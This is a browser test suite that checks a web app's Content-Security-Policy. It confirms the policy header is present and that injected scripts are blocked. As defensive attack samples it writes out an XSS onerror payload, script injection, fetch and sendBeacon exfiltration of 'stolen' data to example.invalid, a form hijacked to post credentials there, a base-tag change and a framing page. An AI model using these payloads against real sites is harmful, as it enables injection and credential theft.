import { afterAll, beforeAll, describe, expect, it } from "vitest";

import { startStack, type Stack, type Visit } from "./support/stack.js";

// The Content-Security-Policy of the production bundle, in a real browser.
// Two things are proven: the app itself never violates the policy, through a
// whole session; and the policy is really enforced, by attempting inside the
// page what an injected script would attempt and seeing the browser refuse.
//
// The attempts run in a task of the page's own (a timer callback). Code that
// the test's debugging connection runs directly is exempt from parts of the
// policy, and a script in the page would not be.

let stack: Stack;

beforeAll(async () => {
  stack = await startStack();
}, 120_000);

afterAll(async () => {
  await stack.dispose();
});

async function open(): Promise<Visit> {
  const visit = await stack.visit();
  await visit.page.goto("/");
  await visit.page.getByRole("heading", { name: "Sign in" }).waitFor();
  return visit;
}

/** The directives violated since the visit began, without duplicates. */
function violated(visit: Visit): string[] {
  return [...new Set(visit.observed.violations.map((violation) => violation.split(" ")[0] ?? ""))];
}

/** Waits until each directive has been reported as violated (reports arrive after the fact). */
async function expectViolations(visit: Visit, directives: readonly string[]): Promise<void> {
  await expect
    .poll(() => violated(visit), { timeout: 10_000 })
    .toEqual(expect.arrayContaining([...directives]));
}

describe("the app under its Content-Security-Policy", () => {
  it("is served with the policy as a header and built into the page, on every file of the bundle", async () => {
    const visit = await stack.visit();
    try {
      const page = await visit.page.goto("/");
      const html = (await page?.text()) ?? "";
      const script = /src="(\/assets\/[^"]+\.js)"/.exec(html)?.[1] ?? "";
      const style = /href="(\/assets\/[^"]+\.css)"/.exec(html)?.[1] ?? "";

      expect(html).toMatch(
        /<meta http-equiv="Content-Security-Policy" content="default-src &#39;none&#39;;/,
      );
      expect(script).not.toBe("");
      expect(style).not.toBe("");
      for (const path of ["/", script, style, "/favicon.svg"]) {
        const response = await visit.context.request.get(path);
        const policy = response.headers()["content-security-policy"] ?? "";

        expect(response.status(), path).toBe(200);
        expect(policy, path).toContain("default-src 'none'");
        expect(policy, path).toContain("script-src 'self'");
        expect(policy, path).toContain("require-trusted-types-for 'script'");
        expect(policy, path).toContain("frame-ancestors 'none'");
        expect(policy, path).not.toMatch(/unsafe-inline|unsafe-eval|data:|blob:|\*/);
        expect(response.headers()["x-content-type-options"], path).toBe("nosniff");
        expect(response.headers()["x-frame-options"], path).toBe("DENY");
      }
    } finally {
      await visit.close();
    }
  });

  it("never violates it: signing in, every page, a status check, signing out everywhere", async () => {
    const visit = await open();
    try {
      const { page } = visit;
      await page.getByLabel("Email address").fill(stack.supervisor.email);
      await page.getByLabel("Password").fill(stack.supervisor.password);
      await page.getByRole("button", { name: "Sign in" }).click();
      await page.getByRole("heading", { name: "Overview" }).waitFor();
      await page.getByText("Ready", { exact: true }).first().waitFor();
      await page.getByRole("button", { name: "Check again" }).click();
      await page.getByRole("link", { name: "Account" }).click();
      await page.getByRole("heading", { name: "Account" }).waitFor();
      await page.goto("/#/nowhere");
      await page.getByRole("heading", { name: "Page not found" }).waitFor();
      await page.getByRole("link", { name: "Account" }).click();
      await page.getByRole("button", { name: "Sign out everywhere…" }).click();
      await page.getByRole("button", { name: "Yes, sign out everywhere" }).click();
      await page.getByText("You have signed out everywhere.").waitFor();
      // Reports arrive after the fact: give a late one the time to arrive.
      await page.waitForTimeout(500);

      // Every response was parsed with the contract's Zod schemas on the way,
      // which is where an attempt to compile them would have shown.
      expect(visit.observed.violations).toEqual([]);
      expect(visit.observed.errors).toEqual([]);
      expect(visit.appConsole()).toEqual([]);
    } finally {
      await visit.close();
    }
  });
});

describe("the policy is enforced: inside the page, an injected script cannot", () => {
  it("evaluate strings as code", async () => {
    const visit = await open();
    try {
      const outcome = await visit.page.evaluate(
        () =>
          new Promise<Record<string, string>>((resolve) => {
            setTimeout(() => {
              const attempts: Record<string, () => unknown> = {
                // Indirect, so that it is the page's own eval that is asked.
                eval: () => (0, eval)("1 + 1") as unknown,
                // eslint-disable-next-line @typescript-eslint/no-implied-eval, @typescript-eslint/no-unsafe-call -- the attempt is the test
                Function: () => new Function("return 1")() as unknown,
              };
              resolve(
                Object.fromEntries(
                  Object.entries(attempts).map(([name, attempt]) => {
                    try {
                      attempt();
                      return [name, "ran"];
                    } catch {
                      return [name, "refused"];
                    }
                  }),
                ),
              );
            }, 0);
          }),
      );

      expect(outcome).toEqual({ eval: "refused", Function: "refused" });
      await expectViolations(visit, ["require-trusted-types-for"]);
    } finally {
      await visit.close();
    }
  });

  it("write HTML or script into the page, or create a Trusted Types policy to do so", async () => {
    const visit = await open();
    try {
      const outcome = await visit.page.evaluate(
        () =>
          new Promise<{ results: Record<string, string>; injected: boolean; text: string }>(
            (resolve) => {
              setTimeout(() => {
                const marker = globalThis as unknown as { injected?: boolean };
                const attempts: Record<string, () => void> = {
                  innerHTML: () => {
                    document.createElement("div").innerHTML =
                      "<img src=x onerror='globalThis.injected=true'>";
                  },
                  insertAdjacentHTML: () => {
                    document.body.insertAdjacentHTML("beforeend", "<b>injected</b>");
                  },
                  "document.write": () => {
                    // eslint-disable-next-line @typescript-eslint/no-deprecated -- the attempt is the test
                    document.write("<b>injected</b>");
                  },
                  "inline script": () => {
                    const script = document.createElement("script");
                    script.textContent = "globalThis.injected = true";
                    document.head.append(script);
                  },
                  "external script": () => {
                    const script = document.createElement("script");
                    script.src = "https://example.invalid/injected.js";
                    document.head.append(script);
                  },
                  "event handler attribute": () => {
                    const button = document.createElement("button");
                    button.setAttribute("onclick", "globalThis.injected = true");
                    document.body.append(button);
                    button.click();
                    button.remove();
                    if (marker.injected !== true) {
                      throw new Error("the handler did not run");
                    }
                  },
                  "a policy named default": () => {
                    const factory = (
                      globalThis as unknown as {
                        trustedTypes: { createPolicy(name: string, rules: object): unknown };
                      }
                    ).trustedTypes;
                    factory.createPolicy("default", { createHTML: (html: string) => html });
                  },
                };
                const results = Object.fromEntries(
                  Object.entries(attempts).map(([name, attempt]) => {
                    try {
                      attempt();
                      return [name, "done"];
                    } catch {
                      return [name, "refused"];
                    }
                  }),
                );
                resolve({
                  results,
                  injected: marker.injected === true,
                  text: document.body.textContent,
                });
              }, 0);
            },
          ),
      );

      expect(outcome.results).toEqual({
        innerHTML: "refused",
        insertAdjacentHTML: "refused",
        "document.write": "refused",
        "inline script": "refused",
        "external script": "refused",
        "event handler attribute": "refused",
        "a policy named default": "refused",
      });
      expect(outcome.injected).toBe(false);
      expect(outcome.text).not.toContain("injected");
      await expectViolations(visit, ["require-trusted-types-for", "trusted-types"]);
    } finally {
      await visit.close();
    }
  });

  it("add styles, load anything from elsewhere, or send data anywhere but this origin", async () => {
    const visit = await open();
    try {
      // Requests the browser lets through to the network pass this handler; refused ones never do.
      const reached: string[] = [];
      await visit.context.route(
        (url) => url.origin !== stack.origin,
        async (route) => {
          reached.push(route.request().url());
          await route.abort();
        },
      );

      const outcome = await visit.page.evaluate(
        () =>
          new Promise<Record<string, unknown>>((resolve) => {
            setTimeout(() => {
              const heading = document.querySelector("h1");
              const before = heading === null ? "" : getComputedStyle(heading).color;
              heading?.setAttribute("style", "color: rgb(1, 2, 3)");
              const sheet = document.createElement("style");
              sheet.textContent = "h1 { color: rgb(1, 2, 3) !important; }";
              document.head.append(sheet);
              const after = heading === null ? "" : getComputedStyle(heading).color;

              const image = new Promise<string>((settle) => {
                const element = new Image();
                element.addEventListener("load", () => {
                  settle("loaded");
                });
                element.addEventListener("error", () => {
                  settle("refused");
                });
                element.src = "https://example.invalid/pixel.png";
              });
              const send = (url: string): Promise<string> =>
                fetch(url, { method: "POST", body: "stolen" }).then(
                  () => "sent",
                  () => "refused",
                );
              // sendBeacon only says that the request was queued; the browser refuses it afterwards.
              navigator.sendBeacon("https://example.invalid/beacon", "stolen");
              const base = document.createElement("base");
              base.href = "https://example.invalid/";
              document.head.append(base);
              const baseChanged = !document.baseURI.startsWith(location.origin);

              void Promise.all([
                image,
                send("https://example.invalid/collect"),
                send("http://127.0.0.1:1/collect"),
              ]).then(([imageOutcome, elsewhere, anotherPort]) => {
                resolve({
                  restyled: before !== after,
                  image: imageOutcome,
                  elsewhere,
                  anotherPort,
                  baseChanged,
                });
              });
            }, 0);
          }),
      );

      expect(outcome).toEqual({
        restyled: false,
        image: "refused",
        elsewhere: "refused",
        anotherPort: "refused",
        baseChanged: false,
      });
      await expectViolations(visit, [
        "style-src-attr",
        "style-src-elem",
        "img-src",
        "connect-src",
        "base-uri",
      ]);
      // Nothing was sent: no request for another origin reached the network.
      expect(reached).toEqual([]);
    } finally {
      await visit.close();
    }
  });

  it("submit a form, so typed credentials cannot be posted anywhere by the browser", async () => {
    const visit = await open();
    try {
      const { page } = visit;
      await page.getByLabel("Email address").fill(stack.supervisor.email);
      await page.getByLabel("Password").fill("typed-but-never-posted");

      await page.evaluate(() => {
        setTimeout(() => {
          const form = document.querySelector("form");
          if (form !== null) {
            // What the browser would do if the page's own handler were gone.
            form.action = "https://example.invalid/collect";
            form.submit();
          }
        }, 0);
      });

      await expectViolations(visit, ["form-action"]);
      expect(new URL(page.url()).origin).toBe(stack.origin);
      expect(visit.observed.requests.filter((request) => request.method === "POST")).toEqual([]);
    } finally {
      await visit.close();
    }
  });

  it("be shown inside another site's frame", async () => {
    const visit = await stack.visit();
    try {
      const { page } = visit;
      // A page of another origin (the same server under another name) frames the app.
      const elsewhere = stack.origin.replace("127.0.0.1", "localhost");
      await page.route(`${elsewhere}/framing-page`, (route) =>
        route.fulfill({
          contentType: "text/html",
          body: `<!doctype html><title>another site</title><iframe id="victim" src="${stack.origin}/"></iframe>`,
        }),
      );
      await page.goto(`${elsewhere}/framing-page`);
      await page.waitForTimeout(1000);

      const frame = page.frames().find((candidate) => candidate !== page.mainFrame());
      const framed =
        frame === undefined
          ? 0
          : await frame
              .locator("#root")
              .count()
              .catch(() => 0);

      expect(page.frames()).toHaveLength(2);
      expect(framed).toBe(0);
      expect(frame?.url().startsWith(stack.origin)).toBe(false);
    } finally {
      await visit.close();
    }
  });
});
